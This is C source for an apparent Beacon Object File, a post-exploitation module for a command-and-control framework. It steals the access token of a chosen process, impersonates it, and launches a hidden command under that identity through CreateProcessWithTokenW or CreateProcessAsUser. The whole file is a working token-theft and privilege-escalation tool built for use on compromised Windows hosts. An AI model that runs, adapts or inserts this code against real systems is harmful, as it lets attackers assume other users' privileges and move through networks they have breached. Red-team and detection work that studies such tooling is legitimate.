/*
 * bof-tokenimpersonate <pid> [command] [primary]
 *
 * Duplicate the token of <pid>, impersonate it on the current thread and,
 * when a command is given, launch it under that identity.
 *
 * The default path uses ImpersonateLoggedOnUser + CreateProcessWithTokenW
 * (SeImpersonatePrivilege).  Pass primary=1 to build a primary token and use
 * CreateProcessAsUser instead (SeAssignPrimaryTokenPrivilege).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "tokenhelpers.h"

static int run_as(HANDLE imp, const char *cmd, int primary)
{
    HANDLE tok = NULL;
    STARTUPINFOA si;
    STARTUPINFOW sw;
    PROCESS_INFORMATION pi;
    char cmdline[2048];
    int ok = 0;

    bof_strncpy(cmdline, cmd, sizeof(cmdline));
    bof_memzero(&si, sizeof(si));
    bof_memzero(&sw, sizeof(sw));
    bof_memzero(&pi, sizeof(pi));
    si.cb = sizeof(si);
    sw.cb = sizeof(sw);
    sw.dwFlags = STARTF_USESHOWWINDOW;
    sw.wShowWindow = SW_HIDE;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    if (primary) {
        if (!ADVAPI32$DuplicateTokenEx(imp, MAXIMUM_ALLOWED, NULL,
                                       SecurityImpersonation, TokenPrimary,
                                       &tok)) {
            bof_error_win32("DuplicateTokenEx(TokenPrimary)",
                            KERNEL32$GetLastError(),
                            "cannot create a primary token");
            return -1;
        }
        if (ADVAPI32$CreateProcessAsUserA(tok, NULL, cmdline, NULL, NULL,
                                          FALSE, CREATE_NEW_CONSOLE, NULL,
                                          NULL, &si, &pi)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] started PID %lu with CreateProcessAsUser\n",
                         (unsigned long)pi.dwProcessId);
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
            ok = 1;
        } else {
            bof_error_win32("CreateProcessAsUser", KERNEL32$GetLastError(),
                            "SeAssignPrimaryTokenPrivilege / SeIncreaseQuotaPrivilege may be missing");
        }
        KERNEL32$CloseHandle(tok);
        if (ok) return 0;
    }

    {
        wchar_t wcmd[2048];
        bof_a2w(cmdline, wcmd, 2048);
        if (ADVAPI32$CreateProcessWithTokenW(imp, 1 /* LOGON_WITH_PROFILE */,
                                             NULL, wcmd, CREATE_NEW_CONSOLE,
                                             NULL, NULL, &sw, &pi)) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] started PID %lu with CreateProcessWithTokenW\n",
                         (unsigned long)pi.dwProcessId);
            KERNEL32$CloseHandle(pi.hThread);
            KERNEL32$CloseHandle(pi.hProcess);
            return 0;
        }
    }
    bof_error_win32("CreateProcessWithTokenW", KERNEL32$GetLastError(),
                    "SeImpersonatePrivilege is required to start the process");
    return -1;
}

void go(char *args, int alen)
{
    datap parser;
    int pid = 0, primary = 0;
    char *cmd = NULL;
    int clen = 0;
    HANDLE hp, tok = NULL, imp = NULL;
    char line[1024];
    int started = 0;

    BeaconDataParse(&parser, args, alen);
    pid = BeaconDataInt(&parser);
    cmd = BeaconDataExtract(&parser, &clen);
    primary = BeaconDataInt(&parser);
    if (pid <= 0) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: tokenimpersonate <pid> [command] [primary]\n");
        return;
    }

    hp = KERNEL32$OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, (DWORD)pid);
    if (!hp) {
        bof_error_win32("OpenProcess", KERNEL32$GetLastError(),
                        "cannot open the target process; try an elevated context");
        bof_error_num("pid", (unsigned long long)pid);
        return;
    }
    if (!ADVAPI32$OpenProcessToken(hp, TOKEN_DUPLICATE | TOKEN_QUERY |
                                   TOKEN_ASSIGN_PRIMARY, &tok)) {
        bof_error_win32("OpenProcessToken", KERNEL32$GetLastError(),
                        "the process token is not accessible");
        bof_error_num("pid", (unsigned long long)pid);
        KERNEL32$CloseHandle(hp);
        return;
    }
    if (!ADVAPI32$DuplicateTokenEx(tok, MAXIMUM_ALLOWED, NULL,
                                   SecurityImpersonation, TokenImpersonation,
                                   &imp)) {
        bof_error_win32("DuplicateTokenEx", KERNEL32$GetLastError(),
                        "cannot duplicate the token for impersonation");
        KERNEL32$CloseHandle(tok);
        KERNEL32$CloseHandle(hp);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ Token impersonation ================\n");
    bof_token_line(imp, line, sizeof(line));
    BeaconPrintf(CALLBACK_OUTPUT, "[*] target token: %s\n", line);

    if (!ADVAPI32$ImpersonateLoggedOnUser(imp)) {
        bof_error_win32("ImpersonateLoggedOnUser", KERNEL32$GetLastError(),
                        "the token cannot be impersonated (wrong token type or privilege)");
    } else {
        bof_token_line(imp, line, sizeof(line));
        BeaconPrintf(CALLBACK_OUTPUT, "[+] impersonating: %s\n", line);
        if (cmd && cmd[0]) {
            if (run_as(imp, cmd, primary) == 0) started = 1;
        }
        if (!ADVAPI32$RevertToSelf())
            bof_error_win32("RevertToSelf", KERNEL32$GetLastError(),
                            "the thread may still be impersonating");
        else
            BeaconPrintf(CALLBACK_OUTPUT, "[*] reverted to the original identity\n");
    }

    if (cmd && cmd[0] && !started && !primary)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] try primary=1 if CreateProcessWithTokenW was denied\n");

    KERNEL32$CloseHandle(imp);
    KERNEL32$CloseHandle(tok);
    KERNEL32$CloseHandle(hp);
}
